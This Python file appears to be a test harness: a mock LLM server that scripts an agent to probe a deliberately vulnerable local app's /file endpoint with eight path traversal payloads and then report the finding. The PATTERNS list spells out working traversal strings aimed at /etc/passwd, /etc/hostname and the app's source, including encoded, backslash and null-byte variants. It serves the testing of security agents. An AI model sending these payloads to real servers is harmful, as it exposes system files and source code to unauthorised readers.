#!/usr/bin/env python3
"""Mock LLM server driving the Claude-authored agent_core.py ReAct loop
through 8 distinct path traversal patterns against /file, then a single
aggregate report_finding.

Target: vulnerable_app.py's /file endpoint, which does
    path = os.path.join(DOCS_DIR, name)   # naive concat, ../ escapes DOCS_DIR
    open(path).read()

Unlike the SQLi/cmdi mocks (which pass the payload through `params`), the
traversal payloads are placed directly in `path` as a pre-built query string
with `params` left empty. This is deliberate: requests.get(..., params={...})
URL-encodes the value, which would turn the single-URL-encoded pattern (#4)
into the double-encoded pattern (#5). Putting the already-encoded query in the
path preserves each payload exactly as a manual curl would send it, so #4 and
#5 stay distinct. All 8 were verified against vulnerable_app.py first:

  1. basic_dotdot          : ../../../../../../etc/passwd           -> 200, /etc/passwd leaked
  2. absolute_path_override: /etc/hostname                         -> 200, os.path.join abs-path quirk
  3. source_code_disclosure: ../vulnerable_app.py                  -> 200, app source leaked
  4. url_encoded_dotdot    : %2e%2e%2f x6 + etc%2fpasswd           -> 200, Werkzeug decodes once
  5. double_url_encoded    : %252e%252e%252f ...                   -> 404, stays literal (single decode)
  6. backslash_separator   : ..\..\..\etc\passwd                   -> 404, '\' not a sep on Linux
  7. null_byte_truncation  : ../../../../../../etc/passwd%00.txt   -> 500, ValueError embedded null byte
  8. long_traversal_chain  : ../ x18 + etc/passwd                  -> 200, surplus ../ ignored at root

report_finding's evidence is built entirely from the 8 real tool_result
messages the agent sent back, never hard-coded.
"""
import json
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# Each entry: (label, full path+query exactly as it must hit the wire)
PATTERNS = [
    ("basic_dotdot", "/file?name=../../../../../../etc/passwd"),
    ("absolute_path_override", "/file?name=/etc/hostname"),
    ("source_code_disclosure", "/file?name=../vulnerable_app.py"),
    ("url_encoded_dotdot",
     "/file?name=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
    ("double_url_encoded",
     "/file?name=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f"
     "%252e%252e%252f%252e%252e%252fetc%252fpasswd"),
    ("backslash_separator", "/file?name=..\\..\\..\\etc\\passwd"),
    ("null_byte_truncation", "/file?name=../../../../../../etc/passwd%00.txt"),
    ("long_traversal_chain",
     "/file?name=" + "../" * 18 + "etc/passwd"),
]


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        req = json.loads(self.rfile.read(length))
        messages = req.get("messages", [])
        turns_with_tools = sum(
            1 for m in messages if m.get("role") == "assistant" and m.get("tool_calls")
        )

        if turns_with_tools < len(PATTERNS):
            label, path = PATTERNS[turns_with_tools]
            message = {
                "role": "assistant",
                "content": None,
                "tool_calls": [{
                    "id": f"call_{turns_with_tools + 1}",
                    "type": "function",
                    "function": {
                        "name": "http_request",
                        "arguments": json.dumps({
                            "method": "GET",
                            "path": path,
                            "params": {},
                        }),
                    },
                }],
            }
        else:
            tool_results = [m for m in messages if m.get("role") == "tool"]
            lines = []
            for (label, path), tm in zip(PATTERNS, tool_results):
                try:
                    parsed = json.loads(tm.get("content", "{}"))
                    status = parsed.get("status_code")
                    body_excerpt = parsed.get("body_excerpt", "")[:160]
                except Exception:
                    status, body_excerpt = None, str(tm.get("content"))
                lines.append(f"[{label}] path={path!r} -> HTTP {status}: {body_excerpt!r}")
            evidence = "\n".join(lines)
            message = {
                "role": "assistant",
                "content": None,
                "tool_calls": [{
                    "id": "call_final",
                    "type": "function",
                    "function": {
                        "name": "report_finding",
                        "arguments": json.dumps({
                            "title": "Path traversal in /file — 8 payload patterns probed",
                            "severity": "HIGH",
                            "evidence": evidence,
                        }),
                    },
                }],
            }

        resp = {
            "id": "mock-1",
            "object": "chat.completion",
            "choices": [{"index": 0, "message": message, "finish_reason": "tool_calls"}],
        }
        data = json.dumps(resp).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8899
    server = ThreadingHTTPServer(("127.0.0.1", port), Handler)
    print(f"mock_llm_server_traversal listening on 127.0.0.1:{port}")
    server.serve_forever()
